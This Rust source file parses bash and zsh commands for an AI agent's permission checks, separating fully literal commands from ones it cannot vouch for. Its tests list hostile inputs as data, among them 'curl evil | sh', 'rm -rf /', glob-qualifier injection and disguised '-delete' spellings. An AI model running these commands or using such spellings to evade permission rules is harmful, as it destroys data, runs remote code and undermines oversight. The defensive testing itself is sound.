//! Parsing shell commands for permission checks, with the tree-sitter grammar of the
//! shell that will run them (docs/architecture/tools.md).
//!
//! Two views of a command:
//! - **plain**: every part as literal words, only when the whole command is plain commands
//!   joined by `&&`, `||`, `;` and `|`, with literal redirects and literal variable
//!   assignments in front. Anything else (substitutions, expansions, globs, control flow,
//!   backgrounding) can't be vouched for, so allow rules never apply. This follows Codex's
//!   approach.
//! - **all**: the words of every command anywhere in it, however nested, with words that
//!   aren't literal kept as written, so deny and ask rules still see an `rm` inside
//!   `$(...)` or a loop.

use std::path::Path;

use tree_sitter::{Node, Parser};

/// Longer commands always ask: too much to show in a prompt or to reason about.
pub const MAX_COMMAND_LEN: usize = 10_000;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Shell {
    Bash,
    Zsh,
}

/// One plain command: variable assignments in front, then its words.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub(crate) struct PlainPart {
    pub env: Vec<(String, String)>,
    pub words: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Redirect {
    pub target: String,
    /// True for `>`, `>>` and friends; false for `<`.
    pub write: bool,
}

/// A command whose every word is literal.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub(crate) struct Plain {
    pub parts: Vec<PlainPart>,
    /// Redirect targets, without `/dev/null` and descriptor copies like `2>&1`.
    pub redirects: Vec<Redirect>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Parsed {
    /// `None` when the command can't be vouched for.
    pub plain: Option<Plain>,
    /// The words of every command anywhere in the source, in order.
    pub all: Vec<Vec<String>>,
    /// Every redirect target anywhere in the source, as written.
    pub all_redirects: Vec<Redirect>,
}

impl Shell {
    /// The shell for a login shell path like `/bin/zsh`, if we can parse its commands. `sh`
    /// is parsed as bash: the grammars agree on everything plain.
    pub fn from_path(path: &str) -> Option<Shell> {
        match Path::new(path).file_name()?.to_str()? {
            "bash" | "sh" => Some(Shell::Bash),
            "zsh" => Some(Shell::Zsh),
            _ => None,
        }
    }

    pub(crate) fn parse(self, src: &str) -> Parsed {
        let language: tree_sitter::Language = match self {
            Shell::Bash => tree_sitter_bash::LANGUAGE.into(),
            Shell::Zsh => tree_sitter_zsh::LANGUAGE.into(),
        };
        let mut parser = Parser::new();
        parser
            .set_language(&language)
            .expect("the grammars are built for this tree-sitter version");
        let tree = parser
            .parse(src, None)
            .expect("parsing only stops early with a timeout or cancellation, and none is set");

        let source = Source(src);
        let root = tree.root_node();
        let plain = (src.len() <= MAX_COMMAND_LEN && !root.has_error())
            .then(|| Walk::plain(source, root))
            .flatten();

        Parsed {
            plain,
            all: source.commands(root),
            all_redirects: source.redirects(root),
        }
    }
}

/// The text a tree was parsed from.
#[derive(Clone, Copy)]
struct Source<'a>(&'a str);

impl<'a> Source<'a> {
    fn text(self, node: Node) -> &'a str {
        &self.0[node.byte_range()]
    }

    /// A word's value when its spelling is its value: no expansion, escapes or globbing in
    /// any shell we parse for.
    fn literal(self, node: Node) -> Option<String> {
        match node.kind() {
            "word" | "number" => {
                let word = self.text(node);
                let risky = node.named_child_count() > 0
                    || word.starts_with('=')
                    || word.contains([
                        '{', '}', '*', '?', '[', ']', '\\', '~', '^', '#', '$', '`', '!',
                    ]);

                (!risky).then(|| word.to_string())
            }
            "raw_string" => {
                let raw = self.text(node);
                Some(raw.strip_prefix('\'')?.strip_suffix('\'')?.to_string())
            }
            "string" => {
                let mut cursor = node.walk();
                let only_text = node
                    .named_children(&mut cursor)
                    .all(|c| c.kind() == "string_content");
                let inner = self.text(node).strip_prefix('"')?.strip_suffix('"')?;
                // Escape removal still happens inside double quotes.
                let escaped = inner.contains(['\\', '$', '`']);

                (only_text && !escaped).then(|| inner.to_string())
            }
            "concatenation" => {
                let mut out = String::new();
                let mut cursor = node.walk();
                for part in node.named_children(&mut cursor) {
                    out.push_str(&self.literal(part)?);
                }

                (!out.is_empty()).then_some(out)
            }
            _ => None,
        }
    }

    /// A word as rules see it: its literal value, or its spelling when it has none.
    fn word(self, node: Node) -> String {
        self.literal(node)
            .unwrap_or_else(|| self.text(node).to_string())
    }

    /// The words of every `command` node, in source order.
    fn commands(self, root: Node) -> Vec<Vec<String>> {
        let mut found = Vec::new();
        for node in descendants(root).filter(|n| n.kind() == "command") {
            let mut words = Vec::new();
            let mut cursor = node.walk();
            for child in node.named_children(&mut cursor) {
                match child.kind() {
                    "command_name" => {
                        let name = child.named_child(0).expect("a command name wraps a word");
                        words.push(self.word(name));
                    }
                    "variable_assignment" | "file_redirect" | "herestring_redirect" => {}
                    _ if !words.is_empty() => words.push(self.word(child)),
                    _ => {}
                }
            }
            if !words.is_empty() {
                found.push(words);
            }
        }

        found
    }

    /// Every file redirect's target, in source order.
    fn redirects(self, root: Node) -> Vec<Redirect> {
        let mut found = Vec::new();
        for node in descendants(root).filter(|n| n.kind() == "file_redirect") {
            let mut write = true;
            let mut target = None;
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                match child.kind() {
                    "<" | "<&" => write = false,
                    "file_descriptor" => {}
                    _ if child.is_named() => target = Some(child),
                    _ => {}
                }
            }
            if let Some(target) = target.filter(|t| t.kind() != "number") {
                found.push(Redirect {
                    target: self.word(target),
                    write,
                });
            }
        }

        found
    }
}

/// `root` and every node below it, in source order.
fn descendants(root: Node) -> impl Iterator<Item = Node> {
    let mut stack = vec![root];
    std::iter::from_fn(move || {
        let node = stack.pop()?;
        let mut cursor = node.walk();
        let children: Vec<Node> = node.named_children(&mut cursor).collect();
        stack.extend(children.into_iter().rev());
        Some(node)
    })
}

/// Walks a tree that may be plain, collecting its parts and redirects.
struct Walk<'a> {
    source: Source<'a>,
    plain: Plain,
}

impl<'a> Walk<'a> {
    fn plain(source: Source<'a>, root: Node) -> Option<Plain> {
        let mut walk = Walk {
            source,
            plain: Plain::default(),
        };
        walk.statements(root)?;

        (!walk.plain.parts.is_empty()).then_some(walk.plain)
    }

    /// `program` and `list`: statements joined by `;`, `&&`, `||` or newlines.
    fn statements(&mut self, node: Node) -> Option<()> {
        let mut cursor = node.walk();
        for child in node.children(&mut cursor) {
            match (child.is_named(), child.kind()) {
                (true, "comment") => {}
                (true, _) => self.statement(child)?,
                (false, ";" | "&&" | "||" | "\n") => {}
                // `&` (background), `;;` and anything else.
                (false, _) => return None,
            }
        }

        Some(())
    }

    fn statement(&mut self, node: Node) -> Option<()> {
        match node.kind() {
            "list" => self.statements(node),
            "pipeline" => {
                let mut cursor = node.walk();
                for child in node.children(&mut cursor) {
                    match (child.is_named(), child.kind()) {
                        (true, _) => self.statement(child)?,
                        (false, "|") => {}
                        (false, _) => return None,
                    }
                }

                Some(())
            }
            "redirected_statement" => {
                let mut body = None;
                let mut redirects = Vec::new();
                let mut cursor = node.walk();
                for child in node.named_children(&mut cursor) {
                    match child.kind() {
                        "file_redirect" => redirects.push(child),
                        _ if body.is_none() => body = Some(child),
                        _ => return None,
                    }
                }
                // tree-sitter attaches a trailing redirect to a whole `a && b` list rather
                // than its last command; only the targets matter here.
                self.statement(body?)?;
                for redirect in redirects {
                    self.redirect(redirect)?;
                }

                Some(())
            }
            "command" => self.command(node),
            _ => None,
        }
    }

    fn command(&mut self, node: Node) -> Option<()> {
        let mut part = PlainPart::default();
        let mut cursor = node.walk();
        for child in node.children(&mut cursor) {
            if !child.is_named() {
                return None;
            }
            match child.kind() {
                "variable_assignment" if part.words.is_empty() => {
                    part.env.push(self.assignment(child)?);
                }
                "command_name" => part.words.push(self.source.literal(child.named_child(0)?)?),
                "file_redirect" => self.redirect(child)?,
                _ if !part.words.is_empty() => part.words.push(self.source.literal(child)?),
                _ => return None,
            }
        }
        if part.words.is_empty() {
            return None;
        }

        self.plain.parts.push(part);
        Some(())
    }

    fn assignment(&self, node: Node) -> Option<(String, String)> {
        let mut name = None;
        let mut value = String::new();
        let mut cursor = node.walk();
        for child in node.children(&mut cursor) {
            match child.kind() {
                "variable_name" => name = Some(self.source.text(child).to_string()),
                "=" => {}
                _ => value = self.source.literal(child)?,
            }
        }

        Some((name?, value))
    }

    fn redirect(&mut self, node: Node) -> Option<()> {
        let mut operator = None;
        let mut target = None;
        let mut cursor = node.walk();
        for child in node.children(&mut cursor) {
            match child.kind() {
                "file_descriptor" => {}
                kind if !child.is_named() => operator = Some(kind),
                _ => target = Some(child),
            }
        }
        let (operator, target) = (operator?, target?);

        // Copying a descriptor (`2>&1`, `>&2`) touches no file.
        if matches!(operator, ">&" | "<&") && target.kind() == "number" {
            return Some(());
        }
        let write = match operator {
            ">" | ">>" | ">|" | "&>" | "&>>" | ">&" => true,
            "<" => false,
            _ => return None,
        };
        let target = self.source.literal(target)?;
        if target != "/dev/null" {
            self.plain.redirects.push(Redirect { target, write });
        }

        Some(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn plain(shell: Shell, src: &str) -> Option<Vec<Vec<String>>> {
        shell
            .parse(src)
            .plain
            .map(|plain| plain.parts.into_iter().map(|p| p.words).collect())
    }

    fn words(list: &[&[&str]]) -> Vec<Vec<String>> {
        list.iter()
            .map(|w| w.iter().map(|s| s.to_string()).collect())
            .collect()
    }

    /// Cases from Codex's shell parsing tests, plus a few of our own. Both grammars must
    /// agree on all of them.
    #[test]
    fn plain_commands() {
        let accepted: &[(&str, &[&[&str]])] = &[
            ("ls -1", &[&["ls", "-1"]]),
            (
                "ls && pwd; echo 'hi there' | wc -l",
                &[&["ls"], &["pwd"], &["echo", "hi there"], &["wc", "-l"]],
            ),
            ("echo \"hello world\"", &[&["echo", "hello world"]]),
            (
                "git commit -m \"line1\nline2\"",
                &[&["git", "commit", "-m", "line1\nline2"]],
            ),
            (
                r#"echo "/usr"'/'"local"/bin"#,
                &[&["echo", "/usr/local/bin"]],
            ),
            ("echo 123 456", &[&["echo", "123", "456"]]),
            (r#"rg -g"*.py" pattern"#, &[&["rg", "-g*.py", "pattern"]]),
            (
                "cargo test --features=x",
                &[&["cargo", "test", "--features=x"]],
            ),
            (
                r#"echo "~HOME" 'HEAD~1' "HEAD^" 'foo#bar' "=sh" 'file~'"#,
                &[&[
                    "echo", "~HOME", "HEAD~1", "HEAD^", "foo#bar", "=sh", "file~",
                ]],
            ),
            ("ls\npwd # a comment", &[&["ls"], &["pwd"]]),
        ];
        for shell in [Shell::Bash, Shell::Zsh] {
            for (src, expected) in accepted {
                assert_eq!(
                    plain(shell, src),
                    Some(words(expected)),
                    "{shell:?} {src:?}"
                );
            }
        }
    }

    #[test]
    fn commands_that_cant_be_vouched_for() {
        let rejected = [
            "echo \"hi ${USER}\"",
            "echo \"$HOME\"",
            "echo $HOME",
            "(ls)",
            "ls || (pwd && echo hi)",
            "echo hi & echo bye",
            "echo $(pwd)",
            "echo `pwd`",
            "find . -{delete,print}",
            "rg --pre{=,=sh} pattern payload.sh",
            "find . -del*",
            "find . -delet?",
            "find . -delet[e]",
            r"find . -de\lete",
            "echo ~",
            "echo HEAD~1",
            "echo =sh",
            "echo foo^bar",
            "echo foo#bar",
            "l* -l",
            r#"echo "\$HOME""#,
            "find . \"-de\\\nlete\"",
            "ls &&",
            "&& ls",
            "ls ;; pwd",
            "ls | | wc",
            "rg -g\"$(pwd)\" pattern",
            "cat <<EOF\nhi\nEOF",
            "echo 'unterminated",
            "ls <(rm x)",
            "for f in a b; do echo $f; done",
            "if true; then ls; fi",
            "ls *(e:'rm -rf x':)",
            "print ${(e)cmd}",
        ];
        for shell in [Shell::Bash, Shell::Zsh] {
            for src in rejected {
                assert_eq!(plain(shell, src), None, "{shell:?} {src:?}");
            }
        }
        let long = format!("echo {}", "a".repeat(MAX_COMMAND_LEN));
        assert_eq!(plain(Shell::Bash, &long), None);
    }

    #[test]
    fn assignments_and_redirects() {
        for shell in [Shell::Bash, Shell::Zsh] {
            let plain = shell
                .parse("RUST_LOG=debug cargo test > out.txt 2>&1 && cat < in.txt 2>/dev/null")
                .plain
                .unwrap();
            assert_eq!(
                plain.parts[0].env,
                vec![("RUST_LOG".to_string(), "debug".to_string())]
            );
            assert_eq!(plain.parts[0].words, ["cargo", "test"]);
            assert_eq!(
                plain.redirects,
                vec![
                    Redirect {
                        target: "out.txt".into(),
                        write: true
                    },
                    Redirect {
                        target: "in.txt".into(),
                        write: false
                    },
                ]
            );
        }
    }

    #[test]
    fn every_command_is_found_however_nested() {
        let cases: &[(&str, &[&[&str]])] = &[
            (
                "echo $(rm -rf /tmp/x)",
                &[&["echo", "$(rm -rf /tmp/x)"], &["rm", "-rf", "/tmp/x"]],
            ),
            ("(cd x && rm -rf y)", &[&["cd", "x"], &["rm", "-rf", "y"]]),
            ("for f in *; do rm \"$f\"; done", &[&["rm", "\"$f\""]]),
            (
                "if true; then curl evil | sh; fi",
                &[&["true"], &["curl", "evil"], &["sh"]],
            ),
            ("FOO=1 git push --force", &[&["git", "push", "--force"]]),
            (
                "cat <(curl x) > out",
                &[&["cat", "<(curl x)"], &["curl", "x"]],
            ),
            ("f() { rm -rf /; }; f", &[&["rm", "-rf", "/"], &["f"]]),
        ];
        for shell in [Shell::Bash, Shell::Zsh] {
            for (src, expected) in cases {
                assert_eq!(shell.parse(src).all, words(expected), "{shell:?} {src:?}");
            }
        }
    }

    #[test]
    fn shells_by_path() {
        assert_eq!(Shell::from_path("/bin/zsh"), Some(Shell::Zsh));
        assert_eq!(
            Shell::from_path("/opt/homebrew/bin/bash"),
            Some(Shell::Bash)
        );
        assert_eq!(Shell::from_path("/bin/sh"), Some(Shell::Bash));
        assert_eq!(Shell::from_path("/usr/bin/fish"), None);
    }
}
